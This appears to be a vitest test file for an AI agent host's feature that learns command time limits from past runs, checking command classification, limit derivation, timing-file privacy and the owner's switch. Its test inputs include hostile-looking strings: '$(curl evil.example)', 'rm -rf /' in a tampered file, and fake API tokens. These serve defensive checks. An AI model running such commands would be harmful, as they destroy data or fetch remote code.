/**
 * Ledger row P-213: a command's time limit learned from how long the same
 * kind of command took here before. Tables follow the earlier project's
 * tests, in milliseconds.
 */
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { isAbsolute, join, relative, resolve } from 'node:path';
import { afterAll, afterEach, describe, expect, it } from 'vitest';
import type { CommandRunner, ToolRunContext, WorkspaceAccess } from '../../src/agent-host/contracts';
import { coerceArgs } from '../../src/agent-host/tools/argShape';
import { clearCommandTiming, commandKind, commandTiming, createCommandTimingStore, deriveTimeout, setCommandTiming, timingWorkspaceId } from '../../src/agent-host/tools/builtin/commandTiming';
import { createRunCommandTool } from '../../src/agent-host/tools/builtin/shell';
import type { RunCommandPayload } from '../../src/agent-host/tools/builtin/shell';
import type { CommandRequest, CommandResult, RunnerCapabilities, SandboxPolicy } from '../../src/shared/sandbox';
import { Settings } from '../../src/shared/settings';

const base = realpathSync.native(mkdtempSync(join(tmpdir(), 'wb-timing-')));
afterAll(() => rmSync(base, { recursive: true, force: true }));
afterEach(() => clearCommandTiming());
const NOW = new Date('2026-06-01T10:00:00.000Z');
const S = 1000;
const BOUNDS = { floorMs: 30 * S, ceilingMs: 600 * S };

describe('P-213: what counts as the same command', () => {
  // The earlier project's table. Counting by the first word put 44 % of its commands under `cd`.
  const sh: [string, string | null][] = [
    ['cd /x && npm run typecheck 2>&1 | tail -5', 'npm-typecheck'],
    ['cd /x && ls', 'ls'],
    ['cd /x && npm run build', 'npm-build'],
    ['uv run pytest tests/ -q', 'pytest'],
    ['python3 -m pytest', 'py-pytest'],
    ['npx vitest run', 'npx-vitest'],
    ['npm test', 'npm-test'],
    ['cargo build --release', 'cargo-build'],
    ['make -j4 all', 'make-all'],
    ['grep -rn foo .', 'grep'],
    // A trailing filter is not the command.
    ['npm run build | tail -20', 'npm-build'],
    // A filter is the kind only when nothing better is in the line.
    ['cat notes.txt | sort | uniq', 'cat'],
    ['tail -f log.txt', 'tail'],
    // A heredoc body is data: this was once counted as `import`.
    ["cat > f.py <<'EOF'\nimport re\nprint(1)\nEOF", 'cat'],
    // Flags do not hide the module, and a one-liner is not a test run.
    ['python3 -c "print(1)"', 'python3'],
    ['python script.py --fast', 'python'],
    // Wrappers: `timeout 60 npx vitest run` is a vitest run.
    ['timeout 60 npx vitest run', 'npx-vitest'],
    ['timeout -k 5 30 pytest -q', 'pytest'],
    ['nohup npm run serve', 'npm-serve'],
    ['env CI=1 NODE_ENV=test npm test', 'npm-test'],
    ['time make all', 'make-all'],
    // An assignment in front is not the program, and its value is never kept.
    ['API_TOKEN=sk-live-12345 npm run deploy', 'npm-deploy'],
    ['export PATH=$PATH:/x; source .env; ./gradlew build', 'gradlew'],
    ['(cd app && make test)', 'make-test'],
    ['/usr/local/bin/cargo test -- --nocapture', 'cargo-test'],
    ['docker compose up -d', 'docker-compose'],
    ['git status', 'git'],
    ['npm install', 'npm-install'],
    // Nothing recognisable.
    ['', null],
    ['   ', null],
    ['cd /x', null],
    // A "program" that is not a plain name is not kept at all.
    ['"my secret program with spaces" --go', null],
    ['$(curl evil.example)', null],
  ];
  it.each(sh)('sh: %s -> %s', (command, kind) => {
    expect(commandKind(command, 'sh')).toBe(kind);
  });

  const powershell: [string, string | null][] = [
    ['cd C:\\work; npm run typecheck 2>&1 | Select-Object -Last 5', 'npm-typecheck'],
    ['Set-Location app; npm run build', 'npm-build'],
    ['Push-Location app; cargo build --release; Pop-Location', 'cargo-build'],
    ["$env:CI = 'true'; npx vitest run", 'npx-vitest'],
    ['& "C:\\Program Files\\nodejs\\npm.cmd" test', 'npm-test'],
    ['python -m pytest | Out-String', 'py-pytest'],
    ['dotnet test | Tee-Object -FilePath out.txt', 'dotnet-test'],
    ['Measure-Command { npm run build }', 'npm-build'],
    ['Get-Content log.txt | Select-String error', 'select-string'],
    ['Get-Content log.txt | Sort-Object', 'get-content'],
    ['Get-ChildItem -Recurse', 'get-childitem'],
    ['.\\build.ps1 -Release', 'build'],
    ["Set-Content f.py @'\nimport re\nprint(1)\n'@", 'set-content'],
    ['PYTEST.EXE -q', 'pytest'],
    ['cd C:\\work', null],
  ];
  it.each(powershell)('PowerShell: %s -> %s', (command, kind) => {
    expect(commandKind(command, 'powershell')).toBe(kind);
  });

  it('unbalanced quotes do not throw', () => {
    expect(() => commandKind("echo 'unterminated", 'sh')).not.toThrow();
    expect(commandKind("echo 'unterminated", 'sh')).toBe('echo');
  });

  it('a kind never carries an argument, a path or a value', () => {
    for (const [command, kind] of [...sh, ...powershell]) {
      if (kind === null) continue;
      expect(kind, command).toMatch(/^[a-z0-9][a-z0-9._+-]{0,47}$/);
      expect(kind).not.toContain('sk-live');
    }
  });
});

describe('P-213: deriving the limit', () => {
  it('never shortens what was asked for', () => {
    expect(deriveTimeout([1000, 1000, 1000, 1000], { floorMs: 300 * S, ceilingMs: 600 * S })).toBe(300 * S);
  });
  it('a cold workspace has nothing to go on', () => {
    expect(deriveTimeout([], BOUNDS)).toBeNull();
  });
  it('fewer than three samples is no signal', () => {
    expect(deriveTimeout([90_000, 95_000], BOUNDS)).toBeNull();
  });
  it('a slow command gets room: the slowest of a few, times 2.5', () => {
    expect(deriveTimeout([80_000, 82_000, 85_000, 90_000, 95_000], BOUNDS)).toBe(95 * 2.5 * S);
  });
  it('three samples are enough', () => {
    expect(deriveTimeout([60_000, 60_000, 60_000], BOUNDS)).toBe(150 * S);
  });
  it('never passes the policy\'s maximum', () => {
    expect(deriveTimeout(Array.from({ length: 5 }, () => 900_000), BOUNDS)).toBe(600 * S);
  });
  it('one freak run among forty does not set the limit (95th percentile, not the slowest)', () => {
    expect(deriveTimeout([...Array.from({ length: 40 }, () => 1000), 500_000], BOUNDS)).toBe(30 * S);
  });
  it('one stop is not believed; two are, and the longest times 1.5 becomes the floor', () => {
    expect(deriveTimeout([], BOUNDS, [30_000])).toBeNull();
    expect(deriveTimeout([], BOUNDS, [30_000, 60_000])).toBe(90 * S);
    // Still clamped.
    expect(deriveTimeout([], BOUNDS, [500_000, 500_000])).toBe(600 * S);
  });
  it('stops are never averaged in with finished runs: they only matter when the runs gave no raise', () => {
    expect(deriveTimeout([60_000, 60_000, 60_000], BOUNDS, [30_000, 30_000])).toBe(150 * S);
    expect(deriveTimeout([1000, 1000, 1000], BOUNDS, [30_000, 40_000])).toBe(60 * S);
  });
  it('the result is never below the floor or above the ceiling, whatever the history', () => {
    const histories = [[0, 0, 0], [1, 2, 3], [1e9, 1e9, 1e9], [NaN, -5, Infinity, 100, 100, 100], [29_000, 31_000, 400_000]];
    for (const history of histories) {
      for (const kills of [[], [1, 1], [1e9, 1e9]]) {
        const got = deriveTimeout(history, BOUNDS, kills);
        if (got === null) continue;
        expect(got).toBeGreaterThanOrEqual(BOUNDS.floorMs);
        expect(got).toBeLessThanOrEqual(BOUNDS.ceilingMs);
      }
    }
  });
});

describe('P-213: the file', () => {
  const store = (name: string) => {
    const file = join(base, name, 'timing', 'commands.json');
    const logs: string[] = [];
    return { file, logs, open: () => createCommandTimingStore({ file, now: () => NOW, log: (message) => void logs.push(message) }) };
  };

  it('keeps finished runs and stops apart, per folder id, and survives a restart', async () => {
    const { file, open } = store('roundtrip');
    const first = open();
    for (const ms of [40_000, 41_000, 42_000]) first.record('npm-build', { durationMs: ms, timedOut: false, exitCode: 0 }, 'aaaa');
    first.record('npm-build', { durationMs: 5000, timedOut: false, exitCode: 1 }, 'bbbb');
    first.record('npx-vite', { durationMs: 30_000, timedOut: true, exitCode: null }, 'aaaa');
    await first.flush();
    const second = open();
    expect(second.history('npm-build', 'aaaa')).toEqual([40_000, 41_000, 42_000]);
    // A failing build still took that long.
    expect(second.history('npm-build', 'bbbb')).toEqual([5000]);
    expect(second.history('npm-build', 'cccc')).toEqual([]);
    expect(second.history('npx-vite', 'aaaa')).toEqual([]);
    expect(second.kills('npx-vite', 'aaaa')).toEqual([30_000]);
    expect(JSON.parse(readFileSync(file, 'utf8'))).toEqual({
      version: 1,
      updatedAt: NOW.toISOString(),
      workspaces: { aaaa: { 'npm-build': { ok: [40_000, 41_000, 42_000], killed: [] }, 'npx-vite': { ok: [], killed: [30_000] } }, bbbb: { 'npm-build': { ok: [5000], killed: [] } } },
    });
  });

  it('holds kinds and durations only: a command line handed over as a kind is not written', async () => {
    const { file, open } = store('private');
    const timings = open();
    timings.record('curl -H "Authorization: Bearer sk-live-12345" https://x.example', { durationMs: 10, timedOut: false, exitCode: 0 }, 'aaaa');
    timings.record('npm-test', { durationMs: 10, timedOut: false, exitCode: 0 }, '/home/dana/Private Clients');
    timings.record('npm-test', { durationMs: 10, timedOut: false, exitCode: 0 }, 'aaaa');
    await timings.flush();
    const text = readFileSync(file, 'utf8');
    expect(text).not.toContain('sk-live');
    expect(text).not.toContain('dana');
    expect(Object.keys(JSON.parse(text).workspaces.aaaa)).toEqual(['npm-test']);
  });

  it('a run that never started is not a duration', () => {
    const timings = store('never-started').open();
    timings.record('npm-test', { durationMs: 3, timedOut: false, exitCode: null }, 'aaaa');
    expect(timings.history('npm-test', 'aaaa')).toEqual([]);
  });

  it('keeps the newest forty per kind', () => {
    const timings = store('cap').open();
    for (let n = 1; n <= 45; n += 1) timings.record('ls', { durationMs: n, timedOut: false, exitCode: 0 });
    expect(timings.history('ls')).toHaveLength(40);
    expect(timings.history('ls')[0]).toBe(6);
  });

  it('a damaged file is an empty start, and a file someone edited can add nothing but timings', () => {
    const broken = store('broken');
    mkdirSync(join(base, 'broken', 'timing'), { recursive: true });
    writeFileSync(broken.file, '{not json');
    const timings = broken.open();
    expect(timings.history('npm-test', 'aaaa')).toEqual([]);
    expect(broken.logs.join('\n')).toContain('could not be read');
    expect(() => timings.record('npm-test', { durationMs: 1, timedOut: false, exitCode: 0 }, 'aaaa')).not.toThrow();

    const edited = store('edited');
    mkdirSync(join(base, 'edited', 'timing'), { recursive: true });
    writeFileSync(edited.file, JSON.stringify({ version: 1, workspaces: { aaaa: { 'npm-test': { ok: [5, 'x', -1, 7], killed: 'no' }, 'rm -rf /': { ok: [1] }, __proto__: { ok: [1] } } } }));
    const read = edited.open();
    expect(read.history('npm-test', 'aaaa')).toEqual([5, 7]);
    expect(read.kills('npm-test', 'aaaa')).toEqual([]);
    expect(read.history('rm -rf /', 'aaaa')).toEqual([]);
    expect(read.history('constructor', 'aaaa')).toEqual([]);
  });

  it('a folder and its review copy share one id, and the id names no folder', () => {
    const id = timingWorkspaceId('/home/dana/shop');
    expect(id).toMatch(/^[0-9a-f]{16}$/);
    expect(timingWorkspaceId('/home/dana/shop/.git/waivebot-worktrees/abc-123')).toBe(id);
    expect(timingWorkspaceId('/home/dana/other')).not.toBe(id);
  });
});

describe('P-213: run_command', () => {
  const CONTAINED: RunnerCapabilities = { kind: 'linux-namespaces', available: true, fsWriteConfined: true, fsReadDenied: true, networkOff: true, networkAllowlist: false, processTreeKill: true, verifiedHere: true, note: '' };
  const tool = createRunCommandTool({ platform: 'linux' });

  function rig(name: string, options: { maxTimeoutMs?: number } = {}) {
    const dir = join(base, name);
    const root = join(dir, 'workspace');
    mkdirSync(root, { recursive: true });
    const policy = {
      botId: 'assistant',
      workspaceRoot: root,
      readablePaths: [],
      writablePaths: [],
      deniedPaths: [],
      readOnlyPaths: [],
      scratchDir: join(dir, 'scratch'),
      stateDir: join(dir, 'state'),
      network: { mode: 'off' },
      envAllowlist: [],
      limits: { defaultTimeoutMs: 30_000, shellTimeoutMs: 120_000, maxTimeoutMs: options.maxTimeoutMs ?? 3_600_000, maxStdoutBytes: 1024, maxStderrBytes: 1024 },
      preset: 'ask',
    } as SandboxPolicy;
    const requests: CommandRequest[] = [];
    let next: CommandResult = { exitCode: 0, stdout: '', stderr: '', truncated: false, timedOut: false, cancelled: false, durationMs: 5 };
    const runner: CommandRunner = {
      capabilities: () => Promise.resolve(CONTAINED),
      run: (request) => {
        requests.push(request);
        return Promise.resolve(next);
      },
    };
    const workspace: WorkspaceAccess = {
      root,
      resolve: (input) => {
        const abs = resolve(root, input);
        const rel = relative(root, abs);
        return Promise.resolve({ ok: true, abs, rel, insideWorkspace: rel === '' || (!rel.startsWith('..') && !isAbsolute(rel)) });
      },
      relative: (abs) => relative(root, abs),
    };
    const ctx = { botId: 'assistant', unattended: false, signal: new AbortController().signal, policy, workspace, services: { runner } } as unknown as ToolRunContext;
    const run = async (raw: { command: string; timeout_seconds?: number }, result?: Partial<CommandResult>) => {
      next = { exitCode: 0, stdout: '', stderr: '', truncated: false, timedOut: false, cancelled: false, durationMs: 5, ...result };
      const parsed = coerceArgs(tool.schema, raw);
      if (!parsed.ok) throw new Error(parsed.error);
      const descriptor = await tool.approval?.(parsed.args, ctx);
      const output = await tool.run(parsed.args, ctx);
      return { payload: descriptor?.payload as RunCommandPayload, output, request: requests[requests.length - 1] };
    };
    const file = join(dir, 'timing', 'commands.json');
    return { run, file, root, workspaceId: timingWorkspaceId(root) };
  }

  it('the owner\'s switch is on by default', () => {
    expect(Settings.parse({}).agent.learnedTimeouts).toBe(true);
  });

  it('with nothing configured the limit is what was asked for, and nothing is recorded', async () => {
    const r = rig('unconfigured');
    expect(commandTiming()).toBeNull();
    expect((await r.run({ command: 'npm run build', timeout_seconds: 30 })).payload.timeoutMs).toBe(30_000);
  });

  it('learns within three runs: the limit asked for is raised, the approved limit is the one that runs', async () => {
    const r = rig('learn');
    setCommandTiming({ file: r.file, enabled: () => true, now: () => NOW, log: () => undefined });
    for (let n = 0; n < 3; n += 1) {
      const first = await r.run({ command: 'cd . && npm run build 2>&1 | tail -5', timeout_seconds: 30 }, { durationMs: 60_000 });
      expect(first.payload.timeoutMs).toBe(30_000);
    }
    const fourth = await r.run({ command: 'npm run build', timeout_seconds: 30 }, { durationMs: 61_000 });
    expect(fourth.payload.timeoutMs).toBe(150_000);
    expect(fourth.request?.timeoutMs).toBe(150_000);
    // Another kind in the same folder is untouched.
    expect((await r.run({ command: 'npm run lint', timeout_seconds: 30 })).payload.timeoutMs).toBe(30_000);
    // Asked for more than was learned: never lowered.
    expect((await r.run({ command: 'npm run build', timeout_seconds: 900 })).payload.timeoutMs).toBe(900_000);
  });

  it('never raises past the policy\'s maximum', async () => {
    const r = rig('ceiling', { maxTimeoutMs: 100_000 });
    setCommandTiming({ file: r.file, enabled: () => true, now: () => NOW, log: () => undefined });
    for (let n = 0; n < 3; n += 1) await r.run({ command: 'npm run build', timeout_seconds: 30 }, { durationMs: 90_000 });
    expect((await r.run({ command: 'npm run build', timeout_seconds: 30 })).payload.timeoutMs).toBe(100_000);
  });

  it('a command that was stopped twice gets longer the third time, and says why when the raised limit fires', async () => {
    const r = rig('kills');
    setCommandTiming({ file: r.file, enabled: () => true, now: () => NOW, log: () => undefined });
    const stopped = { exitCode: null, timedOut: true, durationMs: 30_010 };
    const one = await r.run({ command: 'npx vite build', timeout_seconds: 30 }, stopped);
    expect(one.output.modelText).not.toContain('taken longer here before');
    const two = await r.run({ command: 'npx vite build', timeout_seconds: 30 }, stopped);
    expect(two.payload.timeoutMs).toBe(30_000);
    const three = await r.run({ command: 'npx vite build', timeout_seconds: 30 }, { ...stopped, durationMs: 45_010 });
    expect(three.payload.timeoutMs).toBe(45_000);
    expect(three.output).toMatchObject({ ok: false, status: 'timeout' });
    expect(three.output.modelText).toContain('stopped after 45 seconds');
    expect(three.output.modelText).toContain('The limit was 30 seconds as asked, raised by the app because this kind of command has taken longer here before.');
  });

  it('a cancelled run is not recorded, and what is written is the kind and the time, never the command', async () => {
    const r = rig('written');
    setCommandTiming({ file: r.file, enabled: () => true, now: () => NOW, log: () => undefined });
    await r.run({ command: 'API_TOKEN=sk-live-12345 npm run deploy -- --target "Dana Private"' }, { durationMs: 1234 });
    await r.run({ command: 'npm run deploy' }, { cancelled: true, exitCode: null, durationMs: 99 });
    await commandTiming()?.flush();
    const text = readFileSync(r.file, 'utf8');
    expect(JSON.parse(text).workspaces).toEqual({ [r.workspaceId]: { 'npm-deploy': { ok: [1234], killed: [] } } });
    expect(text).not.toContain('sk-live');
    expect(text).not.toContain('Dana');
    expect(text).not.toContain(r.root);
  });

  it('switched off by the owner: nothing is derived and nothing recorded', async () => {
    const r = rig('off');
    let on = true;
    setCommandTiming({ file: r.file, enabled: () => on, now: () => NOW, log: () => undefined });
    for (let n = 0; n < 3; n += 1) await r.run({ command: 'npm run build', timeout_seconds: 30 }, { durationMs: 60_000 });
    on = false;
    expect(commandTiming()).toBeNull();
    expect((await r.run({ command: 'npm run build', timeout_seconds: 30 }, { durationMs: 60_000 })).payload.timeoutMs).toBe(30_000);
    on = true;
    expect(commandTiming()?.history('npm-build', r.workspaceId)).toHaveLength(3);
  });
});
